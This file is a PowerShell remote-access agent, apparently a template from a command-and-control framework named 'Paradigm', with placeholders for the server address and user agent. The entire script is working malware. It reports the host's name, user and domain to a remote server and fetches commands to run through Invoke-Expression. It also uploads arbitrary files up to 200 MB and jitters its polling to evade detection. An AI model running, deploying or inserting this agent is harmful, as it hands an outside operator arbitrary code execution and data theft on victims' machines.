__PARADIGM_TLS_INIT__
    $server    = "__PARADIGM_SERVER__"
    $sleepTime = 2
    $failCount = 0
    $maxFails  = 5
    $maxOutput = 512000  # truncate command output beyond 500 KB to avoid OOM / JSON errors
    $maxUploadBytes = 200 * 1024 * 1024  # 200 MB upload cap (base64 expands ~1.33x)
    $uaHeaders = @{ "User-Agent" = "__PARADIGM_USER_AGENT__" }

    function Invoke-UploadFile($filePath) {
        $fileInfo = Get-Item $filePath
        if ($fileInfo.Length -gt $maxUploadBytes) {
            throw "File too large ($([math]::Round($fileInfo.Length / 1MB, 1)) MB). Max upload size is $([math]::Round($maxUploadBytes / 1MB)) MB."
        }
        $bytes    = [System.IO.File]::ReadAllBytes($filePath)
        $b64      = [Convert]::ToBase64String($bytes)
        $baseName = $fileInfo.Name
        $body  = @{ filename = $baseName; content = $b64 } | ConvertTo-Json -Compress
        Invoke-RestMethod -Uri "$server/upload" -Method Post -ContentType "application/json" -Body $body -Headers $uaHeaders -ErrorAction Stop
    }

    function Post-Result($id, $ok, $result) {
        # Truncate oversized output to prevent JSON serialization failures
        if ($result -and $result.Length -gt $maxOutput) {
            $result = $result.Substring(0, $maxOutput) + "`n`n[...truncated at $maxOutput chars]"
        }
        $cwd = (Get-Location).Path
        $body = @{
            id     = $id
            ok     = [bool]$ok
            result = $result
            cwd    = $cwd
        } | ConvertTo-Json -Compress
        Invoke-RestMethod -Uri "$server/outwards" -Method Post -ContentType "application/json" -Body $body -Headers $uaHeaders -ErrorAction Stop
    }


    function Register-Agent {

        $arch = if ([Environment]::Is64BitProcess) { "x64" } else { "x86" }
        $proc = (Get-Process -Id $PID).ProcessName
        $body = @{
            hostname = $env:COMPUTERNAME
            username = $env:USERNAME
            domain   = $env:USERDOMAIN
            pid      = $PID
            arch     = $arch
            proc     = $proc
            sleep    = $sleepTime
        } | ConvertTo-Json -Compress

        try {
            $resp = Invoke-RestMethod -Uri "$server/register" -Method Post -ContentType "application/json" -Body $body -Headers $uaHeaders -ErrorAction Stop
            $script:agentId = $resp.id
            Write-Host "Registered agent with id $agentId"
        }
        catch {
            Write-Warning "Failed to register: $($_.Exception.Message)"
            $script:agentId = $null
        }
    }

    function Check-In {
        $cwd  = (Get-Location).Path
        $arch = if ([Environment]::Is64BitProcess) { "x64" } else { "x86" }
        $proc = (Get-Process -Id $PID).ProcessName
        $body = @{
            id       = $agentId
            hostname = $env:COMPUTERNAME
            username = $env:USERNAME
            domain   = $env:USERDOMAIN
            pid      = $PID
            cwd      = $cwd
            arch     = $arch
            proc     = $proc
            sleep    = $sleepTime
        } | ConvertTo-Json -Compress

        try {
            Invoke-RestMethod -Uri "$server/checkin" -Method Post -ContentType "application/json" -Body $body -Headers $uaHeaders -ErrorAction Stop
        }
        catch {
            Write-Warning "Check-in failed: $($_.Exception.Message)"
        }
    }

    # --- main ---
    # Retry registration until success
    while (-not $agentId) {
        Register-Agent
        if (-not $agentId) { Start-Sleep -Seconds $sleepTime }
    }

    while ($true) {
        try {
            # Heartbeat
            Check-In
            $failCount = 0  # any successful server contact resets the counter

            $resp = Invoke-WebRequest -UseBasicParsing -Uri "$server/inwards?id=$agentId" -Method Get -Headers $uaHeaders -ErrorAction Stop

            if ($resp.StatusCode -eq 204 -or -not $resp.Content) {
                # Add jitter: +/-20% to avoid fingerprintable polling cadence
                $jitter = $sleepTime * 0.2
                $actual = $sleepTime + (Get-Random -Minimum (-$jitter) -Maximum $jitter)
                if ($actual -lt 0.1) { $actual = 0.1 }
                Start-Sleep -Seconds $actual
                continue
            }
            $data = $resp.Content | ConvertFrom-Json

            if ($data.action -eq "re-register") {
                Write-Host "Server requested re-registration..."
                Register-Agent
                Start-Sleep -Seconds $sleepTime
                continue
            }

            $job = $data
            $id  = $job.id
            $op  = $job.op

            Write-Host "Received job $id ($op)"

            $ok = $true
            $result = ""

            # Built-in: change sleep interval
            if ($op -match '^__sleep__\s+([\d.]+)$') {
                $sleepTime = [double]$Matches[1]
                $result = "Sleep interval set to $sleepTime seconds"
                $ok = $true
            }
            elseif ($op -eq '__kill__') {
                $result = "Agent terminated"
                $ok = $true
                try { Post-Result -id $id -ok $ok -result $result } catch {}
                break
            }
            elseif ($op -match '^__upload__\s+(.+)$') {
                $uploadPath = $Matches[1].Trim("'`"")
                try {
                    Invoke-UploadFile $uploadPath
                    $result = "Uploaded: $uploadPath"
                    $ok = $true
                }
                catch {
                    $ok = $false
                    $result = $_.Exception.Message
                }
            }
            else {
                try {
                    $result = Invoke-Expression $op 2>&1 | Out-String -Width 4096
                    $ok = $true
                }
                catch {
                    $ok = $false
                    $result = $_.Exception.Message
                }
            }

            try {
                Post-Result -id $id -ok $ok -result $result
                $failCount = 0
            }
            catch {
                $failCount++
                Write-Warning "Failed to post result ($failCount/$maxFails): $($_.Exception.Message)"
                if ($failCount -ge $maxFails) { break }
            }
        }
        catch {
            $failCount++
            Write-Warning "Server contact failed ($failCount/$maxFails): $($_.Exception.Message)"
            if ($failCount -ge $maxFails) {
                Write-Host "Server unreachable $maxFails times in a row. Exiting."
                break
            }
            # Exponential backoff capped at 60s: sleepTime * 2^(failCount-1)
            $backoff = [math]::Min($sleepTime * [math]::Pow(2, $failCount - 1), 60)
            Start-Sleep -Seconds $backoff
        }
    }
